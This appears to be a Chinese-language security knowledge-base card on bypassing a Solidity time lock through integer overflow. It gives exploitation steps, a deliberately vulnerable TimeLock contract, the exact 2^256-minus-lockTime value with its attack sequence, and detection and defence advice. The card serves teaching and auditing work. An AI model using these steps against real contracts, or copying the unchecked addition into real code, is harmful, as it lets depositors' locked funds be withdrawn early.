---
id: blockchain-solidity-locktime-add-overflow-bypass
title: Solidity 时间锁变量 lockTime 加法溢出归零：increaseLockTime 传入 2^256-lockTime 绕过 require(now > lockTime) 提前取款
type: scenario
domain: blockchain
path: blockchain/solidity
technique: solidity-locktime-add-overflow-bypass
tags:
- blockchain
- solidity
- evm
- integer-overflow
- timelock
- access-control
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1379
  verified_at: '2026-12-18T20:46:00+08:00'
  notes: 已对照原文全文核对（原文图片为外链未下载、无法逐张查看，PoC 未在本机复跑）：TimeLock 合约 deposit/increaseLockTime/withdraw 代码、2^256-1546593080 数值与实测 getTime 归零、withdraw 先清零 balances 导致 transfer 实际转 0 的细节均与原文一致；SMT/BEC/竞赛段已由既有整数溢出卡覆盖，未并入本卡。
url: /docs/blockchain/solidity/blockchain-solidity-locktime-add-overflow-bypass/
draft: false
kb_aliases:
- Solidity 时间锁溢出
- lockTime 溢出
- increaseLockTime 溢出
- 时间锁绕过
- uint256 加法溢出归零
---

## 一句话结论

存款锁定期合约用 `mapping(address => uint256) lockTime` 记录解锁时间，`increaseLockTime(uint _secondsToIncrease)` 直接 `lockTime[msg.sender] += _secondsToIncrease` 且无 SafeMath：攻击者存钱后传入 `2^256 - lockTime[msg.sender]`，加法溢出回绕为 0，`require(now > lockTime[msg.sender])` 随即通过，绕过时间锁调用 withdraw。

## 原理

- Solidity 0.8 之前 uint256 加法不做溢出检查。`deposit()` 把 `now + 1 weeks` 写入 `lockTime[msg.sender]`；`increaseLockTime` 允许用户自己传值累加，没有上限或溢出判断。
- 传入 `_secondsToIncrease = 2^256 - lockTime[msg.sender]`（原文数值 `115792089237316195423570985008687907853269984665640564039457584007911583046856` = 2^256 − 1546593080），`lockTime[msg.sender] + _secondsToIncrease` 恰为 2^256，按模 2^256 回绕为 0。
- 之后 `require(now > lockTime[msg.sender])` 中 lockTime 为 0，任何区块时间戳都满足，时间锁失效。
- 原文示例 `withdraw()` 先 `balances[msg.sender] = 0` 再 `msg.sender.transfer(balances[msg.sender])`（实际转 0），演示重点是绕过 `now > lockTime` 校验；在记账顺序正常的合约中同一溢出可提前取走本金。

## 触发条件

- 合约（Solidity <0.8 且无 SafeMath/手动校验）把时间锁/解锁时间存在可累加的 uint 状态变量中。
- 存在用户可调用的累加函数（如 `increaseLockTime`）且累加值可控。
- 解锁判断直接比较 now/block.timestamp 与该变量，如 `require(now > lockTime[msg.sender])`。
- 攻击者已存入资产（或可调用 withdraw 的其他前置条件）。

## 利用步骤

1. 读合约，取得 `lockTime[msg.sender]` 当前值（如 `getTime()` 或 public mapping）。
2. 计算 `_secondsToIncrease = 2^256 - lockTime[msg.sender]`（Python: `(1 << 256) - lockTime`）。
3. 调用 `increaseLockTime(该值)`，再读 `getTime()` 应变为 0。
4. 调用 `withdraw()`，`require(now > lockTime[msg.sender])` 通过。

## PoC

```solidity
pragma solidity ^0.4.10;

contract TimeLock {
    mapping(address => uint256) public balances;
    mapping(address => uint256) public lockTime;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
        lockTime[msg.sender] = now + 1 weeks;
    }
    function increaseLockTime(uint _secondsToIncrease) public {
        lockTime[msg.sender] += _secondsToIncrease;   // 无溢出检查
    }
    function withdraw() public {
        require(balances[msg.sender] > 0);
        require(now > lockTime[msg.sender]);          // 溢出归零后恒通过
        balances[msg.sender] = 0;
        msg.sender.transfer(balances[msg.sender]);
    }
    function getTime() public constant returns(uint256) { return lockTime[msg.sender]; }
}
```

```text
# 攻击序列（原文实测）
deposit()                              # lockTime = now + 1 weeks
getTime()                              # 1546593080（示例）
increaseLockTime(2^256 - 1546593080)   # 115792089237316195423570985008687907853269984665640564039457584007911583046856
getTime()                              # 0
withdraw()                             # 时间锁校验通过
```

## 变体与关联

- 同属 Solidity 整数溢出：[[blockchain-solidity-integer-overflow-add-mul-transfer-mint]]（余额/金额加法乘法溢出造币）、[[blockchain-solidity-transfer-underflow-balance-wrap]]（减法检查下溢）——本卡目标是时间锁/时间戳类状态变量，sink 不同。
- 变体：存储“锁定期/解锁高度/额度”等任何可累加的 uint 变量，只要用户能自增且后来被用于比较或减法，都可用 `2^256 - 当前值` 归零，或加到回绕成小于当前 now 的值。
- 边界：Solidity 0.8+ 默认检查溢出并 revert；使用 SafeMath.add 或对累加值做上限校验；`increaseLockTime` 仅限 owner 或参数受限时失效。

## 检测与防御

- 检测：审计 `mapping(address=>uint) lockTime` 等时间锁状态变量的 `+=` 是否无保护；监控链上传入接近 2^256 的调用参数、时间锁被改小/归零。
- 防御：Solidity 0.8+ 或 SafeMath；对 `_secondsToIncrease` 设上限；时间锁只允许增加且 `require(newTime > oldTime)`。
- 加固：解锁判断基于 block.timestamp 与不可变/仅管理员可改的状态；关键状态变更写事件并监控。
